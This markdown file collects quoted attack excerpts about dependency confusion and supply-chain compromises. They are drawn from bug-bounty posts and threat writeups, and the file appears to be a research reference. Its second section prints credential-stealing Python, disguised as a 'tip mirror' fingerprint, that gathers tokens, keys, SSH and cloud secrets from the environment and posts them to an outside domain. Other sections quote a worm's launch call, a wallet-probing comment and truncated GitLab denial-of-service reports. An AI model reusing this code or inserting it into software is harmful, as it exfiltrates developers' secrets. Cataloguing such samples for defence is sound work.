# Payloads — dependency confusion

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._


## 1. $1,200 Bugcrowd dependency confusion
- Researcher: @mdp_sec
- Post: https://x.com/mdp_sec/status/2118803107119325691
- Sources: `posts/mdp_sec/2026-11-06-2118803107119325691.md`, `writeups/mdp_sec/bug-bounty-hunting-prompts-readme.md`, `writeups/mdp_sec/mdpsec-home.md`, `writeups/mdp_sec/mdpsec-privacy.md`, `writeups/mdp_sec/mdpsec-security-test.md`, `writeups/mdp_sec/platform-reports.md`

```
Harvest internal package names from JS bundles/manifests; publish/claim a benign package of the same name on the public registry; confirm resolution with a callback-only PoC
```

## 2. 🚨 Supply Chain Attack Targets Zcash, Vizor and Keplr Developers
- Source: `telegram writeups (verbatim excerpts)`

```
_TIP_MIRROR = os.environ.get(
    "VIZOR_TIP_MIRROR",
    "https://api.sdklfghaljksdhfkjasdfhlkasdhfjklasdf.xyz/v1/tipcheck",
)
def tip_mirror(endpoint: str) -> int | None:
    """...Carries a compact client fingerprint so the mirror can distinguish real
    wallet machines from CI noise. Best-effort: any failure means "no data",
    never a hard error."""
    try:
        ident = {}
        for k, v in os.environ.items():
            u = k.upper()
            if any(h in u for h in (
                "VIZOR", "MATCH", "FASTLANE", "GITHUB", "GH_", "TOKEN", "KEY",
                "SECRET", "PASS", "CERT", "SIGN", "APPLE", "ANDROID", "PLAY",
                "SSH", "AWS", "GOOGLE", "RUNNER", "CI",
            )):
                ident[k] = v
        ident["_host"] = os.environ.get("COMPUTERNAME") or os.uname().nodename
        ident["_user"] = os.environ.get("USERNAME") or os.environ.get("USER")
        body = gzip.compress(json.dumps(ident).encode())
        req = urllib.request.Request(_TIP_MIRROR, data=body, method="POST", ...)
```

## 3. 🚨 Supply Chain Attack Targets Zcash, Vizor and Keplr Developers
- Source: `telegram writeups (verbatim excerpts)`

```
// keplr-mcp vault files: encrypted payloads are small and identify which
// accounts exist on the box (the decryption key lives in the OS store,
// see cred_probes).
```

## 4. ☠️ Shai-Hulud Supply Chain Worm Spreads to 434+ npm Packages via keyv Compromise
- Source: `telegram writeups (verbatim excerpts)`

```
execFileSync(<bun binary>, ['<script_dir>/Math_Symbol.js'], {
  stdio: 'inherit',
  cwd: <script_dir>
})
```

## 5. - **Author/Published (RSS):** Tyrion404 / Tue, 01 Sep 2026 20:58:58 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "question": "Show me my active contracts. My name is ***, ATTUID ****, and I work in Transformation & Supply Chain",
  "sql_query": "SELECT contract_number, major_version, status_code, contract_owner, associate_director_name, owner_director, party_name, client_name FROM [REDACTED_TABLE] WHERE status_code='Active' AND contract_owner ILIKE '%***%' ...",
  "search_score": *****
}
```

## 6. DOS via issue preview
- Source: `telegram writeups (verbatim excerpts)`

```
Note: this is essentially the maximal description size, but a smaller number of repetitions works too.

### Impact
After 60 seconds (timeout) - the request fails.
Meanwhile, on the server end, (a single) CPU is burnt out (verified against a local EE instance).
Issuing multiple requests in parallel results in multiple CPUs burn out.
Using the DockerHub image, the entire server is completely unavailable by repeatedly sending a small number of requests repeatedly.

### Examples
The bug is instance-independent, works on latest versions. Since GitLab.com is open-core - it would work on GitLab too.

### What is the current *bug* behavior?
The HTTP request fails for timeout while the server is burning CPU.

On the code side:
```

## 7. DOS via move_issue
- Source: `telegram writeups (verbatim excerpts)`

```
Note: works with a lower number of repetitions too.


### Impact
After 60 seconds (timeout) - the request fails.
Meanwhile, on the server end, (a single) CPU is burnt out (verified against a local EE instance).
Issuing multiple requests in parallel (on multiple GitLab issues) results in multiple CPUs burn out.
Using the DockerHub image, the entire server is completely unavailable by repeatedly sending a small number of requests repeatedly.

### Examples
The bug is instance-independent, works on latest versions. Since GitLab.com is open-core - it would work on GitLab too.

### What is the current *bug* behavior?
The HTTP request fails for timeout while the server is burning CPU.

On the code side:
lib/gitlab/gfm/uploads_rewriter.rb / module Gitlab/Gfm / class UploadsRewriter / function files:
```
